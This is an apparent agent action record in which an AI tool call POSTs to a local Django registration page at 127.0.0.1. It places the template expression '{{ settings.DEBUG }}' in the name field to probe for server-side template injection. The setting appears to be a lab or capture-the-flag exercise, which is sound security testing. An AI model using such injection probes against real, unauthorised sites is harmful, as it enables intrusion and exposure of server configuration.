# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, POST step1 with {{ settings.DEBUG }} to confirm settings context processor access","directly_call_identifier":"post_step1_settings_debug_ssti","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","headers":"Cookie: csrftoken=BOJGfXokrMpA09MYroyNv16YZ8tdGhLI\nReferer: http://127.0.0.1:32795/accounts/register/step1/","https":"auto","method":"POST","post-params":"csrfmiddlewaretoken=719jX2DKMPsFWtXliB11oUxaKUAUgpd4yFIP2PRU3rH5Msz9zPpEJLtYzSTXMwOC\u0026name={{ settings.DEBUG }}\u0026password=SstiTest123!","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32795/accounts/register/step1/"}}
```

